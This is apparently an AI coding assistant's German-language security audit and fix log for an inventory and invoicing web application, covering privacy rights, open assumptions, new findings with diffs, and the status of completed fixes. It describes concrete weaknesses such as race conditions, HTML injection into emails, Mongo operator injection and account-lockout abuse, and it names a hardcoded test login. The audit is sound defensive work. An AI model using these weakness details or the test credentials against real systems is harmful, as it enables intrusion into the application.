| **DATEV-Datei** | Übergabe an den Steuerberater von Hand | Debitorenkonto, Rechnungsanschrift, Beträge | gesetzliche Pflicht |

Das gebaute Frontend kontaktiert zur Laufzeit **ausschließlich den eigenen
Origin**. Kein Tracking, keine externen Schriften, kein Content-Delivery-Netz,
keine Cookies — die Anwendung setzt nirgends `Set-Cookie` oder
`document.cookie`. Der einzige externe Verweis ist ein Link auf die
EU-Streitschlichtungsplattform im Impressum, und der wird erst bei einem Klick
abgerufen. Ein Einwilligungsbanner ist damit nicht erforderlich; der
`localStorage` trägt nur die Sitzung und ist technisch erforderlich.

### Betroffenenrechte, technisch

| Recht | Umsetzung | Bewertung |
|---|---|---|
| Auskunft | `GET /{kunden,lieferanten,partner,users}/{id}/export` | vorhanden, mit den Einschränkungen #115 bis #117 |
| Berichtigung | die jeweiligen Bearbeitungswege | vorhanden |
| Löschung | Pseudonymisierung mit dokumentierter Begründung aus dem Handelsrecht | im Kern vorhanden, Lücken #83, #84, #85, #90 |
| Datenübertragbarkeit | derselbe Export als JSON | vorhanden, maschinenlesbar |
| Einschränkung und Widerspruch | — | **fehlt**: `is_active` am Kunden hat keine Wirkung (#95) |

---

## Zu prüfen — Annahmen

Was ich nicht am Code belegen konnte und deshalb nicht als Befund führe:

1. **Ist der Resend-Schlüssel aus `backend/.env` noch gültig?** Der Präfix
   stimmt mit dem als kompromittiert dokumentierten überein. Ich habe ihn nicht
   gegen Resend getestet, weil das ein Request an einen Drittanbieter mit deinen
   Zugangsdaten gewesen wäre. Nachsehen im Dashboard unter API Keys.
2. **Läuft auf dem Demo-Server der Zugriffsschutz von Caddy?** Der Block für
   `basic_auth` steht nur als Kommentar in der Konfiguration. Ob die Domain
   offen erreichbar ist, kann ich von hier nicht feststellen.
3. **Existiert auf dem Server noch ein Konto `admin@test.de`?** 73 Testdateien
   verdrahten dazu das Passwort `admin123`, und die Anmeldung prüft keine
   Mindestlänge. Einmal `db.users.find({email: "admin@test.de"})` prüfen.
4. **Gleichzeitigkeitsfenster in #87** sind im Code sichtbar, aber nicht
   nachgestellt. Für einen Beleg bräuchte es zwei parallele Anfragen gegen eine
   Wegwerf-Datenbank.
5. **Die Rundung** in `TaxGroup.add` rundet je Zeile; bei vielen Positionen mit
   dreistelligen Nachkommapreisen könnte der Positionsbetrag im XML um einen Cent
   vom PDF abweichen. Nicht beobachtet, nur aus dem Code abgeleitet.
6. **Reverse-Charge:** Das Bestell-PDF rechnet fest mit 19 %. Das ist
   dokumentierte Absicht für den Lieferantenbeleg. Ob es bei Lieferanten außerhalb
   der EU kaufmännisch richtig ist, entscheidest du mit deinem Steuerberater.

---

## Was ich nicht ausreichend prüfen konnte

- **Den laufenden Server.** Von diesem Rechner gibt es keinen Zugang. Alle
  Aussagen über den Demo-Server stammen aus den Konfigurationsdateien im Repo,
  nicht aus dem tatsächlichen Zustand dort. Ob die Container mit dem aktuellen
  Stand laufen, ob `deploy/server.env` die beschriebenen Werte trägt und ob die
  nächtliche Sicherung wirklich durchläuft, kann nur jemand mit Zugang sagen.
- **Das Zusammenspiel unter Last.** Alle Race-Befunde beruhen auf Codeanalyse.
  Ein Lasttest mit gleichzeitigen Anfragen gegen eine Wegwerf-Datenbank würde
  #87, #69 und #86 entweder bestätigen oder entkräften.
- **Die Testsuite.** Ich habe sie nicht ausgeführt. Sie braucht ein laufendes
  Backend mit einem Konto `admin@test.de` und `admin123`, das auf einer frischen
  Datenbank seit der Zwölf-Zeichen-Regel nicht mehr über die Schnittstelle
  anzulegen ist. Ob die 205 Tests aus dem ersten Durchgang noch grün sind, ist
  damit offen.
- **Die PDF-Ausgabe.** Escaping und Ressourcenfilter habe ich am Code geprüft,
  aber kein PDF erzeugt und keine ZUGFeRD-XML gegen einen Validator gehalten.
- **Das Frontend im Browser.** Keine Klickstrecke, keine Prüfung der
  tatsächlichen Header-Auslieferung durch Caddy, kein Test der
  Inhaltssicherheitsregeln gegen den echten Build.
- **Die Endpunkte einzeln.** Ich habe 15 Sonden mit einem eingeschränkten Konto
  gefahren, nicht alle 310 Routen. Der Rechte-Wächter hängt am Router, was die
  Stichprobe aussagekräftig macht, aber eine vollständige Matrix ist es nicht.

---

## Reihenfolge zum Abarbeiten

**Zuerst, weil es Geld und Bestand betrifft und jeweils klein ist:**

1. **#60** Vorkassefelder in die Sperrliste. Eine Zeile.
2. **#61** Bestell-PUT bewahrt die Lagerfelder. Verhindert Datenverlust beim
   normalen Klicken.
3. **#65** Freitext der Rechnungs-Mail escapen. Eine Zeile plus Test.
4. **#63** und **#64** Rechnung und Lieferschein nur einmal je Warenausgang.
5. **#66** Lieferscheinnummer auf den persistenten Zähler.
6. **#67** Auto-Rechnung nach Position statt nach Produkt bepreisen.
7. **#69** Bestandskorrektur mit Bedingung schreiben.

**Danach die Härtung, ebenfalls klein:**

8. **#70** Source Maps aus dem Image, **#71** Dev-Stack verschickt nichts mehr.
9. **#96** Starlette und python-multipart heben, dann die Tests laufen lassen.
10. **#80**, **#81**, **#82** Token-Lebenszyklus, Bremse am Passwortwechsel,
    Kontosperre entschärfen.
11. **#79** Anmeldeprotokoll, **#93** inaktive Empfänger, **#91** Uploads in
    Blöcken lesen.
12. **#83**, **#84**, **#85** die drei Lücken im Löschkonzept.

**Mittlere Umbauten:**

13. **#62** und **#76** Positionen zusammenführen und gegen das Modell
    validieren — dieselbe Stelle, gemeinsam billiger.
14. **#72** und **#73** Mail-HTML an den Rändern escapen und die
    Abweichungs-Mail serverseitig rendern.
15. **#68**, **#86**, **#89** die verbliebenen Buchungspfade atomar machen.
16. **#75** Operatorenprüfung an den zehn Stellen und der Sucher dazu.
17. **#77**, **#78**, **#92** Wertebereiche, Statuslisten, Längengrenzen.
18. **#88** Zeitstempel vereinheitlichen, mit Migration.

**Größer, und eher eine Entscheidung als eine Aufgabe:**

19. **#90** Mitarbeiterdaten in Altbelegen, zusammen mit der ausstehenden
    Migration.
20. **#95** Kunden sperren können, ohne sie zu pseudonymisieren.
21. **#104** und **#106** Abhängigkeiten ausmisten, Container härten.
22. **#119** eigener Datenbanknutzer statt Administrator.
23. **#121** Impressum und Datenschutzerklärung auf den Betreiber umstellen,
    bevor echte Daten einziehen.

**Offen beim Betreiber, unverändert aus dem ersten Durchgang:** das
Sicherungsziel außer Haus, die Frist für das Versandprotokoll (#120), und neu
die Frage der Verschlüsselung im Ruhezustand (#136).

Nach Freigabe eines Befunds („fix #63") setze ich ihn als eigenen Commit um, mit
Test, wo sinnvoll, und sage dir, was sich am Verhalten ändert und was du manuell
prüfen musst.

---

## Nachprüfung am 2026-09-24 gegen `fb3b003b`

Geprüft gegen den Stand von `origin/main` nach 26 weiteren Commits (zuletzt
PR #11 „Angebot und Auftragsbestaetigung rechnen die Fracht mit"). Jeder Befund
wurde an seiner Fundstelle erneut gelesen; Zeilennummern können sich
verschoben haben.

### Stand der Befunde

| Bereich | Ergebnis |
|---|---|
| #60 – #69 (hoch) | **alle zehn offen**. #67 teilweise verbessert: der Preis kommt jetzt staffelgenau über `utils/pricing.invoice_position_price`, die Zuordnung läuft aber weiterhin über `article_id`, und der Mengen-Rückfall liest weiterhin das nicht existierende Feld `quantity` statt `quantity_production` |
| #70 – #96 (mittel) | **alle 27 offen**. Zwei haben sich verschärft, siehe unten |
| #97 – #138 (klein) | **39 offen, 2 behoben, 1 teilweise** |

**Behoben:**

- **#104** — `requirements.txt` von 96 auf 43 Pakete verkleinert; alle als
  ungenutzt gemeldeten sind raus, Test- und Lintwerkzeuge stehen jetzt in
  `requirements-dev.txt`.
- **#133** — `test_reports/` ist nicht mehr versioniert; im aktuellen Stand
  steht keine Webhook-Adresse mehr. In der Historie bleibt sie, ist aber seit
  dem 2026-09-10 tot.
- **#134 teilweise** — `DEPLOYMENT-CHECKLIST.md` ist gelöscht.
  `README-Docker.md:228` empfiehlt aber weiterhin, per `updateMany` allen
  Nutzern Administratorrechte zu geben.

**Verschärft:**

- **#83** — Das Versandprotokoll speichert seit dem Umbau auf mehrere Empfänger
  je Mail zusätzlich `co_recipients`. Damit überleben nach einer Kundenlöschung
  nicht mehr eine, sondern alle Adressen einer Mail. Der Fix muss beide Felder
  erfassen.
- **#77** — Die neuen Belegfelder `transport_costs` an Angebot, AB und Rechnung
  sind nackte `float`-Felder und über die normale Bearbeitung setzbar.
  `NaN` oder ein negativer Betrag gehen durch `frachtbetrag` in den
  Rechnungsbetrag, ins PDF und in die ZUGFeRD-XML. Ein negativer Frachtbetrag
  wirkt wie ein nicht ausgewiesener Rabatt. `Field(None, ge=0)` genügt.

**Abhängigkeiten (#96) neu abgefragt:** 14 der 43 Pakete haben Treffer in OSV,
vorher 21 von 96. Weggefallen sind `cryptography`, `ecdsa`, `python-jose`,
`zeep`, `pyasn1` und die Testwerkzeuge. **Die beiden erreichbaren bleiben
unverändert:** `starlette 0.37.2` und `python-multipart 0.0.20`. Neu dazu
kommen zwei Hinweise zu `anyio 4.10.0` vom 2026-09-18 (Prozesspool und
`TLSStream`); beides nutzt die Anwendung nicht direkt, also niedrig.

---

### #139 | niedrig | K — Auto-Rechnung ohne Kunde endet in einem Entpackungsfehler | `backend/routes/warehouse.py:1302-1303, 1340`

**Problem:** Seit `0c28041b` („Rechnungsbetrag kommt aus dem Vorgang") entpackt
der Warenausgang **drei** Rückgabewerte:

```python
(invoice_id, invoice_number, invoice_ohne_preis) = (
    await _auto_create_outgoing_invoice(db, freight, current_user))
```

Zwei der drei Ausgänge der Funktion liefern auch drei Werte, der Frühausstieg
für eine Fracht ohne Kunden aber nur zwei:

```python
customer_id = freight.get("customer_id")
if not customer_id:
    return None, None
```

**Risiko:** Eine Fracht ohne `customer_id` auf „abgeholt" wirft
`ValueError: not enough values to unpack (expected 3, got 2)`. Der Fehler wird
aufgefangen, protokolliert und als `invoice_error` an die Oberfläche gegeben.
Vorher entstand in diesem Fall stillschweigend keine Rechnung, jetzt steht eine
unverständliche Meldung im Warenausgang. Kein Datenverlust, aber ein
Regressionsfehler, den der neue Test `test_rechnungsbetrag.py` nicht abdeckt.

**Fix:**

```diff
     customer_id = freight.get("customer_id")
     if not customer_id:
-        return None, None
+        return None, None, []
```

**Aufwand:** S

---

### #140 | mittel | S+D — Eine Einkaufsanfrage kann Wettbewerber in dieselbe Mail setzen | `backend/routes/purchase.py:1930-1940, 2100`, `backend/routes/helpers/versand.py:239-261`

**Problem:** Seit 2026-09-17 nimmt jeder Versand eine Liste
`recipient_emails` entgegen und schickt sie als **eine** Mail; alle Empfänger
sehen einander im `To`. Die Prüfung ist dabei gründlich — jede Adresse einzeln,
die erste abgelehnte beendet den Aufruf. Bei der Einkaufsanfrage läuft sie aber
mit `alle_lieferanten=True`, und dann ist **jede** Lieferantenadresse zulässig.
Dass eine Mail nur an ein Haus geht, stellt allein die Oberfläche sicher. Der
Code sagt das selbst:

```python
# Mehrere Adressen in einem Aufruf gehen in **eine** Mail und sehen
# einander. Genau deshalb buendelt die Oberflaeche nur Adressen **desselben
# Lieferanten** (CLAUDE.md 5.9b) ... Hier kommt deshalb je Lieferant ein
# eigener Aufruf an.
```

**Risiko:** Ein Aufruf mit den Adressen zweier Lieferanten — durch einen
Fehler im Dialog oder direkt gegen die Schnittstelle — zeigt beiden, dass
dieselbe Anfrage beim Wettbewerber liegt, und gibt ihnen gegenseitig die
Adressen heraus. Der Inhalt der Mail ist zudem über `filter_supplier_id` auf
**einen** Lieferanten zugeschnitten; der zweite bekäme die Positionen, Druckdaten
und Hinweise des ersten. Genau das, was CLAUDE.md §5.9b ausdrücklich
ausschließt.

**Fix:** Die Adressen serverseitig ihrem Lieferanten zuordnen und mehr als
einen ablehnen. Interne Adressen bleiben erlaubt.

```diff
 async def pruefe_empfaenger_liste(db, adressen, current_user: User, *,
                                   kunden_ids=(), lieferanten_ids=(),
-                                  alle_lieferanten: bool = False) -> dict:
+                                  alle_lieferanten: bool = False,
+                                  nur_ein_haus: bool = False) -> dict:
     ...
+    if nur_ein_haus:
+        haeuser = {lieferant_von.get(a.lower()) for a in adressen
+                   if herkuenfte[a] != INTERN}
+        haeuser.discard(None)
+        if len(haeuser) > 1:
+            raise HTTPException(status_code=422, detail=(
+                "Eine Anfrage geht je Lieferant als eigene Mail - "
+                "Adressen verschiedener Lieferanten nicht mischen."))
```

`erlaubte_adressen` liefert dazu eine Zuordnung Adresse → Lieferant, die es
beim Aufbau der Stammliste ohnehin schon durchläuft. Nebenbei gehört an dieselbe
Stelle eine Obergrenze für die Länge der Liste (siehe #94).

**Aufwand:** S

---

### #142 | hoch | K — Ein Versand setzt jeden Beleg auf „versendet“ zurück | `backend/routes/sales.py:2047-2050, 2788-2791`, `backend/routes/purchase.py:2185-2188, 2928-2931`, `backend/routes/invoices.py:2838-2841`

*Gefunden am 2026-10-12 beim Durchgehen aller Mails der Anwendung.*

**Problem:** Alle fünf Belegversender schreiben nach einem gelungenen Versand
`status: "sent"` — ohne Bedingung. Keiner prüft, wo der Beleg gerade steht,
und die Oberfläche bietet den Versand in jedem Status an (die Rechnung nur
nicht bei Storno). Ein zweiter Versand — als Kopie, an eine weitere Adresse,
nach einer Rückfrage — ist Alltag.

```python
await db.invoices.update_one(
    {"id": invoice_id},
    {"$set": {"status": "sent", "updated_at": datetime.now(timezone.utc)}}
)
```

**Risiko:**

| Beleg | vorher | danach |
|---|---|---|
| Rechnung | `paid` | steht wieder offen im **Mahnwesen** (liest `sent`/`overdue` mit Fälligkeit); `assert_aenderbar` greift nicht mehr, Bearbeiten und Löschen sind wieder offen (§5.6a) |
| Rechnung | `overdue` | die Mahnstufe verliert ihren Status |
| Bestellung | `ordered`/`delivered` | fällt aus **Wareneingang und Produktionsplan** (beide lesen nur `ordered`/`delivered`). `sent` steht nicht in `PurchaseOrderStatus` (#78): Speichern auf der Detailseite schickt den Status mit und scheitert mit 422; „Bestellt“ erscheint wieder, das PDF verschwindet |
| Angebot | `approved`/`ordered` | „Bestellung erzeugen“ und „Bestellt“ lehnen ab („muss zuerst freigegeben werden“); die Artikelnummer gilt dort wieder als offen und wird beim Umbenennen nachgezogen |
| Einkaufsanfrage | `ordered`/`quoted` | erscheint wieder als offen |

Besonders die Bestellung ist kein Randfall: §5.5d sieht ausdrücklich vor,
erst „Bestellt“ zu setzen und *danach* das PDF zu verschicken.

**Fix:** Ein Helfer für alle fünf, die Bedingung im Filter des Updates.
Der Versand setzt `sent_at` immer, den Status nur aus einem Entwurf heraus;
die Bestellung kennt `sent` gar nicht und behält ihren Status.

```python
VERSAND_HEBT = {"sales_quote": ("draft",), "order_confirmation": ("draft", "pending"),
                "purchase_inquiry": ("draft", "pending"), "invoice": ("draft",),
                "purchase_order": ()}

await sammlung.update_one({"id": beleg_id, "status": {"$in": list(vorher)}},
                          {"$set": {"status": "sent"}})
```

Dazu `scripts/repair_versandstatus.py` für den Altbestand — er setzt nur
zurück, wo der Beleg den früheren Stand selbst belegt (Lieferung, AB,
Freigabe, Zahlung, Mahnung, Storno, Folgebeleg).

**Aufwand:** S

---

### Offene Frage zum Betrieb

Eine Notiz vom 2026-09-18 nennt den Server `wawi.enol-app.com` als
Prod-Server. Am 2026-09-16 hieß es noch „Demo mit Mock-Daten". Stehen dort
inzwischen echte Kunden- und Rechnungsdaten, steigen mehrere Einstufungen:
**#70** (Quelltext öffentlich), **#82** (Aussperren ohne Zugangsdaten),
**#79** (kein Anmeldeprotokoll) und **#136** (unverschlüsselte Volumes)
gehören dann eine Stufe höher, und **#121** (Impressum und Datenschutzerklärung
nennen den Entwickler als Verantwortlichen) wird eine Pflichtfrage.

---

### Offen beim Betreiber (Stand 2026-09-25)

Der Code ist fertig, auf dem Server fehlt noch alles davon. Reihenfolge
beim Ausrollen, Befehle in `deploy/README-Server.md`:

1. **Vorher sichern:** `deploy/backup.sh`, danach `restore.sh --probe`
   (Abschnitt 10c). Eine alte `business_central_probe` einmal von Hand
   entfernen (#135).
2. **Branch pushen und nach `main` bringen**, dann auf dem Server
   aktualisieren (Abschnitt 8a).
3. **Vor dem Neubau:** `MONGO_APP_PASSWORD` in `server.env` setzen und
   `deploy/mongo-app-nutzer.sh` laufen lassen (#119). Ohne das startet das
   Backend nicht.
4. **Nach dem Neubau Migrationen**, jeweils erst `--dry-run` (Abschnitt 8b):
   - `migrate_beleg_dates` (#88),
   - `migrate_nutzer_namen` (#141),
   - `migrate_vertreter_ids` (#85/#48),
   - `migrate_kundendatei_namen` (#90),
   - `cleanup_freight_docs --apply` (#84).
5. **Prüfen:**
   - HTTPS und Caddy-Log ohne Token (`docker compose … logs caddy`, #79),
   - `.map`-Dateien liefern 404 (#70),
   - eine Rechnung als E-Rechnung durch einen Validator schicken (#51),
   - im Bestand nach Texten über 20.000 Zeichen suchen, bevor #92 greift.
6. **Festlegen:**
   - Löschfrist des Versandprotokolls (`SENT_EMAILS_AUFBEWAHRUNG_TAGE`, #120),
   - Aufbewahrung der Container-Logs (Anmelde- und Zugriffslog, #79),
   - Verschlüsselung der Volumes (#136).
7. **Firmendaten** unter Einstellungen → Unternehmen vollständig pflegen:
   Impressum und Datenschutzerklärung lesen sie (#121). Den Wortlaut rechtlich
   prüfen lassen, den Hoster in der Erklärung benennen.
8. **Resend-Schlüssel** aus der alten `backend/.env` im Resend-Dashboard
   widerrufen (#2, #71).

### Stand der Umsetzung (zweiter Durchgang)

| Befund | Status |
|---|---|
| #61 Bestell-PUT streift die Lagerfelder ab | **erledigt** 2026-09-24 in `a6aa0980` — `helpers.bewahre_serverfelder`, 13 Unit- und 3 Integrationstests, A/B-verifiziert |
| #63 Zweite Ausgangsrechnung über denselben Warenausgang | **erledigt** 2026-09-24 in `bbb94ccd` — `_rechnung_zur_fracht`, Rückwärtsschritte bleiben erlaubt; 3 Integrationstests, A/B-verifiziert (ohne Fix 2 bzw. 4 Rechnungen) |
| #60 Vorkasse über PUT setzbar | **erledigt** 2026-09-24 in `6f58769d` — beide Felder in `INVOICE_GESPERRT`; Unit- und 3 Integrationstests, A/B-verifiziert (ohne Fix Schlussrechnung mit 5.000 € erfundener Zahlung) |
| #66 Lieferscheinnummer aus „höchste + 1" | **erledigt** 2026-09-24 in `96236b47` — Generator in `numbering.py`, Sucher-Test gegen max+1/count+1; A/B-verifiziert (ohne Fix LS-2026-00001 mehrfach) |
| #96 Abhängigkeiten (erreichbarer Teil) | **erledigt** 2026-09-24 in `07c1c1dd` — fastapi 0.141.1, starlette 1.7.0, python-multipart 0.0.32; Sucher-Tests auf `tests/_routen.py` umgestellt; volle Suite A/B. **Offen:** die zwölf nicht oder nur mittelbar erreichbaren Pakete (Pillow, PyJWT, urllib3, WeasyPrint u. a.) |
| #67 Auto-Rechnung bepreist nach Produkt | **erledigt** 2026-09-24 in `ba24e940` — Zuordnung über die Angebots-Positionsnummer, auch „Aus Lieferschein"; Menge aus `quantity_production` statt 0; 12 Unit- und 3 Integrationstests, A/B-verifiziert (ohne Fix 6.000 statt 4.500 €, Lagerware mit Menge 0) |
| #64 Frachtanmeldung ohne Statusfilter | **erledigt** 2026-09-24 in `66e33d67` — bedingte Reservierung je Position mit Rückbau, 409 mit Begründung, Oberfläche zeigt sie an; 3 Integrationstests, A/B-verifiziert (ohne Fix vier Frachten bei vier Klicks) |
| #62 Doppelte Lagerentnahme über die AB | **erledigt** 2026-09-24 in `ac04e8a2` — Entnahmefelder aus dem Bestand, ausgelagerte Position nicht entfernbar, Schreiben nur bei unverändertem Entnahmestand; 9 Unit- und 3 Integrationstests, A/B-verifiziert (ohne Fix Bestand 2.000 statt 6.000) |
| #65 Rechnungs-Mail: Freitext und Kundenname roh im HTML | **erledigt** 2026-09-24 in `a39f2fac` — `invoices.rechnungs_mail_html` escaped Freitext (`clean_text_block`), Kunden- und Firmennamen und Rechnungsnummer; 6 Unit-Tests und ein Sucher über alle Versender, der auf dem alten Stand genau hier anschlägt. Die gespeicherten Stammdaten in `email_service.py` bleiben Befund #72 |
| #68 Zahlung auf stornierte Rechnung, Zahlungsliste als Read-Modify-Write | **erledigt** 2026-09-24 in `f29e4c27` — Statussperre (auch Storno-Beleg), `is_full_payment` im Zweifel `False`, Gutschriften erst bedingt verrechnen mit Rückbau, Zahlungsliste nur bei unveränderter Länge (Neuversuch), `settle` bedingt; 10 Integrationstests, A/B-verifiziert (ohne Fix: von vier gleichzeitigen Teilzahlungen eine übrig, Gutschrift doppelt, stornierte Rechnung auf `paid`). Kundenbezug der Gutschrift seit #89 geprüft |
| #69 Bestandskorrektur schreibt absolut ohne Bedingung | **erledigt** 2026-09-24 in `1a75b5a1` — `quantity_before` aus dem Dialog (409 bei Abweichung), bedingtes Update auf Menge/Status/Lager-Kunde, reservierte Position gesperrt; 5 Integrationstests, A/B-verifiziert (ohne Fix Bestand 9.500 statt 2.000, vier gleichzeitige Korrekturen alle angenommen) |
| #89 „Gutschrift verrechnen" lässt die Rechnung unberührt | **erledigt** 2026-09-24 in `4bafbad7` — Verrechnung als Zahlung über `_zahlung_buchen` (gemeinsam mit `confirm-payment`), Kundenvergleich an beiden Stellen, Statussperre, Restbetrag in `payment-info` wie `paid_amount`; 7 Integrationstests, A/B-verifiziert (ohne Fix `paid_amount` leer, fremde Gutschrift angenommen). Schließt auch den offenen Punkt aus #68. **Offen:** Altbestand ohne Zahlungseintrag (nur bei echten Daten relevant) |
| #86 Musterbestätigung: zweimal buchbar, absolutes Schreiben | **erledigt** 2026-09-24 in `8df98581` — Position zuerst bedingt belasten mit Rückbau, `$inc` im Musterlager, Unique-Index `sample_article_key`, dazu derselbe Fehler im Wareneingang (`from-incoming`); 3 Integrationstests, A/B-verifiziert (ohne Fix vier Buchungen bei vier Klicks, 8.000 Muster aus 5.000 geliefert) |
| #73 Abweichungs-Mail als Tag-Salat | **erledigt** 2026-09-24 in `79ca80ef` — Server baut die Mail aus Textteilen (`abweichungs_mail_html`), Vorschau über `deviation-email-render` aus derselben Funktion, tote Dialog-Kopie im Wareneingang entfernt; 11 Tests (Unit, Sucher, API), Regression A/B ohne Abweichung. Nicht im Browser und nicht mit echtem Versand geprüft |
| #80 Token überlebt den Passwortwechsel | **erledigt** 2026-09-24 in `ea6ff69a` — `token_version` am Nutzer, `tv` im Token (auch Download), hochgezählt bei `change-password`/`set-password`; Versionsnummer statt `iat`-Vergleich (Sekundenauflösung), eigene Sitzung bekommt neues Token; 4 Unit- und 4 Integrationstests, A/B-verifiziert (ohne Fix altes Token 200 statt 401) |
| #139 Auto-Rechnung ohne Kunde: Entpackungsfehler | **erledigt** 2026-09-24 in `afc51dee` — `return None, None, []`, Sucher über alle Ausgänge der Funktion; ohne Fix beide Tests rot |
| #71 Dev-Stack verschickt echte E-Mails | **erledigt** 2026-09-24 in `8cbb689f` — `RESEND_API_KEY`/`SENDER_EMAIL` im Dev-Compose leer gesetzt, `.env.example` ergänzt, Absender-Rückfall per `or`; 7 Unit-Tests. **Offen (Betreiber):** Schlüssel in `backend/.env` im Resend-Dashboard prüfen/widerrufen; laufenden Dev-Container mit `docker-compose up -d` neu erstellen |
| #81 Zweiter Passwortkanal ungebremst | **erledigt** 2026-09-24 in `4cfa856f` — eigener `password_change_limiter` je Nutzer-ID (nicht der Login-Zähler, sonst Aussperr-Werkzeug), vor bcrypt geprüft; 5 Integrationstests, A/B-verifiziert (ohne Fix kein 429, richtiges Passwort nach 10 falschen sofort angenommen) |
| #82 Kontosperre als Aussperr-Werkzeug | **erledigt** 2026-09-24 in `bb80bf53` — Sperre je Konto+Herkunft (10), Konto allein nur noch gegen verteiltes Raten (100), Admin-Reset räumt; 4 Integrations- und 5 neue Unit-Tests, A/B-verifiziert (ohne Fix von fremder IP ausgesperrt, Reset wirkungslos). **Bleibt:** 100 verteilte Fehlversuche sperren das Konto 15 Min. |
| #70 Frontend-Quelltext öffentlich (Source Maps) | **erledigt** 2026-09-24 in `44e7587d` — `GENERATE_SOURCEMAP=false` im Dockerfile, `.map` → 404 in nginx; echter Build ohne `.map`. **Offen (Betreiber):** Frontend auf dem Server neu bauen und `curl -I …/static/js/main.*.js.map` prüfen |
| #75 Mongo-Operatoren an Stellen, die der Sucher nicht sah | **erledigt** 2026-09-24 in `d1210700` — `as_id`/`optional_id`/neu `as_ids` an 29 Stellen (die zehn aus dem Audit plus Anhang-IDs der Mail-Versender und alle `$in`-Listen), Sucher als Datenflussanalyse mit Selbsttest; 12 API-Tests, A/B-verifiziert (ohne Fix alle zwölf durchgelassen) |
| #87 Zweite AB / zweite Logistikposition bei Gleichzeitigkeit | **erledigt** 2026-09-24 in `189fdf0c` — `ab_anlage_sperre` am Angebot für beide AB-Wege (auch der Kreuzweg), partieller Unique-Index je Bestellung, `send_to_logistics` reserviert vor dem Insert; 4 Integrationstests, A/B-verifiziert — der Eintritt ist jetzt nachgestellt (ohne Fix vier ABs bei viermal „Bestellt“) |
| #78 Statusfelder als freier Text | **erledigt** 2026-09-24 in `952cf05e` — `Literal` an vier Update-Modellen, Lagerware und reservierte Positionen per PUT gesperrt, merged/cancelled an der Bestellung gesperrt, AB-Statuswechsel gegen Liste; 10 Integrationstests, A/B-verifiziert. **Offen:** Übergangsregeln der AB (etwa aus `cancelled` zurück) |
| #140 Einkaufsanfrage kann Wettbewerber in eine Mail setzen | **erledigt** 2026-09-24 in `540d6a50` — `nur_ein_haus`/`fuer_lieferant` in `pruefe_empfaenger_liste`, Adressen serverseitig ihrem Lieferanten zugeordnet; 10 Unit-Tests, am alten Code nachgestellt (zwei Lieferanten angenommen). Obergrenze der Liste bleibt bei #94 |
| #93 Ausgeschiedene Mitarbeiter als interne Empfänger | **erledigt** 2026-09-24 in `cd2c262e` — Filter auf aktive, nicht gelöschte Nutzer; 4 Unit-Tests, gegen echtes MongoDB nachgeprüft |
| #77 NaN, Infinity und negative Beträge | **erledigt** 2026-09-24 in `a36ab649` — Middleware `StrengesJson` gegen NaN/Infinity in jedem JSON-Rumpf, Untergrenzen an den Eingabemodellen der Rechnung, `assert_keine_negativen_betraege` für die dict-Endpunkte, KW/Menge im Wareneingang; 18 Unit- und 14 API-Tests, komplette Suite A/B identisch. Nachgestellt: NaN-Rechnung gespeichert, Betrag leer, PDF 500 |
| #130 Firmenkunden namenlos in Mahnwesen/Provision | **erledigt** 2026-09-24 in `82b4f743` — drei Stellen und Rechnungsversand über `kunden_anzeige`, Sucher; nachgestellt: Mahnung nannte die Ansprechperson statt der Firma |
| #128 Auslagern ohne Rückbau | **erledigt** 2026-09-25 in `61d31e16` — Rückbauschein je Los, relative Rückbuchung, Bewegung per ID entfernt; 4 Tests direkt gegen den Dienst, 9 Lager-Suiten A/B identisch. Nachgestellt: 4.000 Stk. weder im Lager noch beim Kunden |
| #72 Stammdaten roh im Mail-HTML | **erledigt** 2026-09-25 in `6b96577a` — `_e()` an jeder DB-Stelle in `email_service`, Notizen über `clean_text_block`; `sanitizeMailPreview` für die zwei Inline-Vorschauen. 15 Tests (ohne Fix 14 rot), jsdom-Prüfung, Build grün, 16 Mail-Suiten A/B identisch |
| #74 Transportbezeichner roh im Angebots-PDF | **erledigt** 2026-09-25 in `d500bb5e` — `esc` für Label/`baseName`/`ndSlot`, `zahl()` für Beträge. Nachgestellt: `<style>` im Label ließ die Positionstabelle aus dem PDF verschwinden, Text als Warenwert → 500 |
| #94 Versand ohne Bremse und Wiederholungsschutz | **erledigt** 2026-09-25 in `64454391` — `Versandschutz` in allen sechs Versendern vor dem Rendern: 503 ohne Schlüssel, 30 je Nutzer/10 min (429), 409 bei laufendem oder < 60 s altem Versand an dieselbe Adresse; 16 Unit-/Sucher-Tests, 17 Suiten A/B identisch, kein `send-email` aufgerufen |
| #101 E-Mail-Adresse nicht eindeutig | **erledigt** 2026-09-25 in `6853c42f` — `assert_email_frei` ohne Groß-/Kleinschreibung in Registrierung und `PUT /users`, Unique-Index `user_email` mit Kollation; 6 Integrationstests (ohne Fix 4 rot). Nachgestellt: Bert bekam Annas Adresse und kam danach nicht mehr hinein |
| #88 `created_at` mal Text, mal Datum | **erledigt** 2026-09-25 in `62146662` — 13 Erzeuger schreiben datetime, `migrate_beleg_dates` für den Altbestand (10 Sammlungen, idempotent); Sucher, Migrationstest, Integrationstest, komplette Suite A/B. Nachgestellt: Übersicht zeigte `alt, neu 2, neu 1`. **Offen für den Betreiber:** Migration auf dem Server laufen lassen |
| #103 PDFs unter festem Namen in `/tmp` | **erledigt** 2026-09-25 in `81462a25` — Beleg-PDFs nur im Speicher (`generate_pdf_bytes` + `inline_pdf(inhalt, …)`), `generate_pdf` entfernt; Sucher, Unit- und Gleichzeitigkeitstest. Die Kollision ließ sich unter Windows nicht erzwingen |
| #76 Ein Beleg legt die Übersicht lahm | **erledigt** 2026-09-25 in `795b692d` — `validiere_gegen` (nur geänderte Felder) in PUT von Einkaufsanfrage, Angebot, Rechnung; Einkaufsanfrage über `filter_update`; `lesbare` + `X-Unreadable` in beiden Anfragen-Listen, Hinweis im Frontend. Nachgestellt: Menge „viel“ → Liste 500 |
| #91 Uploads ungebremst im Speicher | **erledigt** 2026-09-25 in `791d518f` — `lese_begrenzt` (1-MB-Blöcke, Abbruch), Signaturprüfung je Endung, Kunden-Lieferschein erst prüfen, dann ersetzen. Nachgestellt: HTML als `.pdf` angenommen; abgelehnter Upload löschte den alten Lieferschein |
| #92 Rumpfgrößen | **teilweise** 2026-09-25 in `791d518f` — Caddy je Pfadgruppe 30/20/4 MB; **nicht lokal mit Caddy validiert**. Längengrenzen an den Modellen nicht umgesetzt |
| #99 bcrypt blockiert den Prozess | **erledigt** 2026-09-25 in `c0127ec0` — `*_async` über `run_in_threadpool`; gemessen `/health` bei 10 Anmeldungen 1,5 s → 0,0 s |
